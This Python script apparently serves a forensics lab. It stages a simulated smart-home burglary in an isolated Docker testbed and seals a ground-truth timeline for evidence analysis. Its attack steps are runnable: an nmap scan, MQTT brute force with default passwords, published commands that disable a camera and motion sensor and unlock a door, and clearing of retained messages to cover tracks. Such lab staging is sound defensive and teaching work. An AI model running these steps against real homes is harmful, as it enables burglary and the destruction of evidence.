#!/usr/bin/env python3
"""Stage the smart-home burglary incident and emit a sealed ground-truth timeline.

Reads: environment credentials (HA_OWNER_USER/PASS, LOCK_MQTT_USER/PASS,
DEV_MQTT_USER/PASS) and the running testbed via `docker`.
Writes: evidence/case/ground-truth.json and evidence/case/ground-truth.json.sha256.

The incident (see docs/03, docs/05):
  G0 owner control unlock  — legitimate, via the Home Assistant API (carries an auth
                             context_user_id). This is the owner-vs-attacker control.
  G1 scan                  — attacker nmap SYN scan of the subnet.
  G2 brute_force           — attacker tries bad MQTT credentials (refused CONNACKs,
                             logged by the broker), then a correct one (success).
  G3 disable motion        — attacker publishes DISABLE to the motion sensor.
  G4 disable camera        — attacker publishes DISABLE to the camera.
  G5 attacker unlock       — attacker publishes UNLOCK directly through the broker
                             (no HA auth context). Same action+target as G0.
  G6 clear_retained        — attacker clears retained messages (zero-length retained
                             PUBLISH) to cover tracks.

Every step is timestamped in UTC at the moment it runs, so the ground truth reflects
the real run, not the illustrative times in the design doc. Nothing is hardcoded that
is secret: credentials come from the environment, exactly like ha_bootstrap.py.

This touches only the isolated lab testbed. Run it against a lab you control.
Usage:  python3 scripts/incident.py [--url http://127.0.0.1:8123]
"""

import argparse
import hashlib
import json
import os
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime, timezone

ATTACKER = "attacker"          # container name
ATTACKER_CLIENTID = "atk-cli"  # the client id the attacker uses for MQTT
BROKER_IP = "172.28.0.10"
CASE_DIR = "evidence/case"

# Topics (match the device simulators)
LOCK_SET = "home/frontdoor_lock/set"
LOCK_STATE = "home/frontdoor_lock/state"
MOTION_SET = "home/motion_hall/set"
CAM_SET = "home/cam_frontdoor/set"


def now() -> str:
    return datetime.now(timezone.utc).isoformat(timespec="seconds").replace("+00:00", "Z")


def env(name: str) -> str:
    value = os.environ.get(name)
    if not value:
        sys.exit(f"missing environment variable {name} (source testbed/.env first)")
    return value


def sh(cmd: list[str], check=True, capture=True) -> subprocess.CompletedProcess:
    return subprocess.run(cmd, check=check, text=True,
                          capture_output=capture)


def dexec(container: str, argv: list[str], check=True) -> subprocess.CompletedProcess:
    return sh(["docker", "exec", container, *argv], check=check)


# ----- fact gathering ------------------------------------------------------

def container_net(container: str) -> dict:
    """Return {ip, mac} for a container on the iotnet network."""
    fmt = ('{{range .NetworkSettings.Networks}}'
           '{{.IPAddress}} {{.MacAddress}}{{end}}')
    out = sh(["docker", "inspect", "-f", fmt, container]).stdout.strip()
    ip, _, mac = out.partition(" ")
    return {"ip": ip, "mac": mac}


# ----- Home Assistant API (owner actions) ----------------------------------

def ha_request(method, url, data=None, token=None, form=False):
    headers = {}
    body = None
    if data is not None:
        if form:
            body = urllib.parse.urlencode(data).encode()
            headers["Content-Type"] = "application/x-www-form-urlencoded"
        else:
            body = json.dumps(data).encode()
            headers["Content-Type"] = "application/json"
    if token:
        headers["Authorization"] = f"Bearer {token}"
    req = urllib.request.Request(url, data=body, headers=headers, method=method)
    with urllib.request.urlopen(req, timeout=30) as resp:
        raw = resp.read()
        return json.loads(raw) if raw else {}


def ha_login_token(url: str) -> str:
    """Log in with the owner's credentials and return an access token.

    Uses HA's auth login_flow (repeatable, unlike the one-time onboarding flow).
    The resulting token represents the authenticated owner session, so actions
    taken with it are recorded by HA with the owner's context_user_id.
    """
    client_id = f"{url}/"
    flow = ha_request("POST", f"{url}/auth/login_flow", {
        "client_id": client_id,
        "handler": ["homeassistant", None],
        "redirect_uri": f"{url}/?auth_callback=1",
    })
    result = ha_request("POST", f"{url}/auth/login_flow/{flow['flow_id']}", {
        "client_id": client_id,
        "username": env("HA_OWNER_USER"),
        "password": env("HA_OWNER_PASS"),
    })
    if result.get("type") != "create_entry":
        sys.exit(f"HA login failed: {json.dumps(result)}")
    token = ha_request("POST", f"{url}/auth/token", {
        "grant_type": "authorization_code",
        "code": result["result"],
        "client_id": client_id,
    }, form=True)["access_token"]
    return token


def ha_find_lock_entity(url: str, token: str) -> str:
    states = ha_request("GET", f"{url}/api/states", token=token)
    for s in states:
        eid = s["entity_id"]
        if eid.startswith("lock.") and "frontdoor" in eid.replace("_", ""):
            return eid
    # fall back to the first lock entity
    for s in states:
        if s["entity_id"].startswith("lock."):
            return s["entity_id"]
    sys.exit("no lock entity found in HA; is MQTT discovery working?")


def ha_call(url, token, domain, service, entity_id):
    return ha_request("POST", f"{url}/api/services/{domain}/{service}",
                      {"entity_id": entity_id}, token=token)


# ----- attacker MQTT helpers (run inside the attacker container) ------------

def atk_pub(user, password, topic, message=None, retain=False, null=False):
    argv = ["mosquitto_pub", "-h", BROKER_IP, "-u", user, "-P", password,
            "-i", ATTACKER_CLIENTID, "-t", topic]
    if retain:
        argv.append("-r")
    if null:
        argv.append("-n")
    elif message is not None:
        argv += ["-m", message]
    return dexec(ATTACKER, argv)


def atk_connect_attempt(user, password) -> bool:
    """One MQTT CONNECT attempt. Returns True on success (valid credentials)."""
    r = dexec(ATTACKER, ["mosquitto_sub", "-h", BROKER_IP, "-u", user,
                         "-P", password, "-i", f"{ATTACKER_CLIENTID}-probe",
                         "-t", "home/#", "-C", "1", "-W", "2"], check=False)
    return r.returncode == 0


# ---------------------------------------------------------------------------

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8123")
    ap.add_argument("--gap", type=float, default=2.0,
                    help="seconds between attacker steps")
    args = ap.parse_args()
    url = args.url.rstrip("/")

    run_id = "SH-2026-001-" + datetime.now(timezone.utc).strftime("run-%Y%m%dT%H%M%SZ")
    try:
        git_sha = sh(["git", "rev-parse", "--short", "HEAD"]).stdout.strip()
    except Exception:
        git_sha = "unknown"

    # Real credentials from the environment (the attacker will "discover" the real one).
    lock_user, lock_pass = env("LOCK_MQTT_USER"), env("LOCK_MQTT_PASS")

    atk = container_net(ATTACKER)
    ha = container_net("homeassistant")
    print(f"[i] run_id={run_id}  attacker={atk}  ha={ha}")

    events = []

    def record(gid, actor, action, target, src, evidence_expected, notes=""):
        ev = {"gid": gid, "t_utc": now(), "actor": actor, "action": action,
              "target": target, "src": src, "evidence_expected": evidence_expected}
        if notes:
            ev["notes"] = notes
        events.append(ev)
        print(f"[+] {gid} {actor:8} {action:18} {target}  @ {ev['t_utc']}")
        return ev

    ha_src = {"host": "homeassistant", "ip": ha["ip"], "mac": ha["mac"],
              "mqtt_clientid": "homeassistant"}
    atk_src = {"host": "attacker", "ip": atk["ip"], "mac": atk["mac"],
               "mqtt_clientid": ATTACKER_CLIENTID}
    atk_src_noid = {**atk_src, "mqtt_clientid": None}

    # --- G0: owner control unlock via HA (earlier in the evening, in isolation) ---
    print("[*] G0: owner unlock via Home Assistant API")
    token = ha_login_token(url)
    lock_entity = ha_find_lock_entity(url, token)
    ha_call(url, token, "lock", "lock", lock_entity)       # ensure locked first
    time.sleep(3)
    record("G0", "owner", "unlock", "frontdoor_lock", ha_src, ["E4a", "E4b"],
           "Legitimate control event via authenticated HA session "
           f"(entity {lock_entity}); carries context_user_id.")
    ha_call(url, token, "lock", "unlock", lock_entity)
    time.sleep(3)
    ha_call(url, token, "lock", "lock", lock_entity)       # owner re-locks; evening quiet
    print("[*] ...quiet period before the intrusion...")
    time.sleep(args.gap * 2)

    # --- G1: attacker scan ---
    record("G1", "attacker", "scan", "subnet-172.28.0.0/24", atk_src_noid,
           ["E1", "E2"], "nmap SYN scan of the lab subnet")
    dexec(ATTACKER, ["nmap", "-sS", "-T4", "-p", "1,22,1883,8123",
                     "-n", "172.28.0.0/24"], check=False)
    time.sleep(args.gap)

    # --- G2: brute force the broker, then succeed ---
    record("G2", "attacker", "brute_force", "broker", atk_src_noid,
           ["E1", "E3b"], "Repeated MQTT CONNECT: wrong credentials refused "
           "(failed CONNACKs in broker log), then the correct one succeeds.")
    for bad in [("admin", "admin"), ("frontdoor", "password"), ("root", "toor")]:
        atk_connect_attempt(*bad)          # refused; logged by the broker
        time.sleep(0.4)
    if not atk_connect_attempt(lock_user, lock_pass):
        print("[!] warning: expected credential did not authenticate", file=sys.stderr)
    print(f"[i] attacker obtained working credentials ({lock_user}:***)")
    time.sleep(args.gap)

    # From here the attacker uses the discovered credentials for every publish
    # (the broker has no per-topic ACLs, so one valid account controls everything).
    # --- G3: disable motion ---
    record("G3", "attacker", "disable", "motion_hall", atk_src, ["E1", "E4b", "E5"],
           "DISABLE published to the motion sensor command topic")
    atk_pub(lock_user, lock_pass, MOTION_SET, "DISABLE")
    time.sleep(args.gap)

    # --- G4: disable camera ---
    record("G4", "attacker", "disable", "cam_frontdoor", atk_src, ["E1", "E4b", "E5"],
           "DISABLE published to the camera command topic")
    atk_pub(lock_user, lock_pass, CAM_SET, "DISABLE")
    time.sleep(args.gap)

    # --- G5: attacker unlock (same action+target as G0, different actor) ---
    record("G5", "attacker", "unlock", "frontdoor_lock", atk_src, ["E1", "E4b", "E5"],
           "UNLOCK published directly through the broker; no HA auth context. "
           "The owner/attacker discrimination case (vs G0).")
    atk_pub(lock_user, lock_pass, LOCK_SET, "UNLOCK")
    time.sleep(args.gap)

    # --- G6: clear retained messages (cover tracks) ---
    record("G6", "attacker", "clear_retained", "broker", atk_src, ["E1", "E3a"],
           "Zero-length retained PUBLISH on device state topics; the post-incident "
           "retained snapshot (E3a) should be empty (negative corroboration).")
    for topic in [LOCK_STATE, "home/motion_hall/state", "home/cam_frontdoor/state",
                  "home/plug_livingroom/state", "home/thermostat_main/state"]:
        atk_pub(lock_user, lock_pass, topic, retain=True, null=True)
    time.sleep(1)

    # --- emit + seal ground truth ---
    gt = {
        "schema": "ground-truth-v1",
        "generated_by": f"incident.py @ {git_sha}",
        "run_id": run_id,
        "timezone": "UTC",
        "events": events,
    }
    os.makedirs(CASE_DIR, exist_ok=True)
    gt_path = os.path.join(CASE_DIR, "ground-truth.json")
    with open(gt_path, "w", encoding="utf-8") as fh:
        json.dump(gt, fh, indent=2, sort_keys=False)
        fh.write("\n")
    digest = hashlib.sha256(open(gt_path, "rb").read()).hexdigest()
    with open(gt_path + ".sha256", "w", encoding="utf-8") as fh:
        fh.write(f"{digest}  ground-truth.json\n")

    print(f"\n[✓] incident complete. {len(events)} events.")
    print(f"[✓] ground truth: {gt_path}")
    print(f"[✓] sealed sha256: {digest}")
    print("[i] SEAL IT: commit ground-truth.json + .sha256 now, BEFORE analysis, e.g.")
    print("      git add -f evidence/case/ground-truth.json* && \\")
    print('      git commit -m "seal ground truth for %s"' % run_id)
    print("[i] Then run scripts/acquire.sh to collect evidence in volatility order.")


if __name__ == "__main__":
    main()
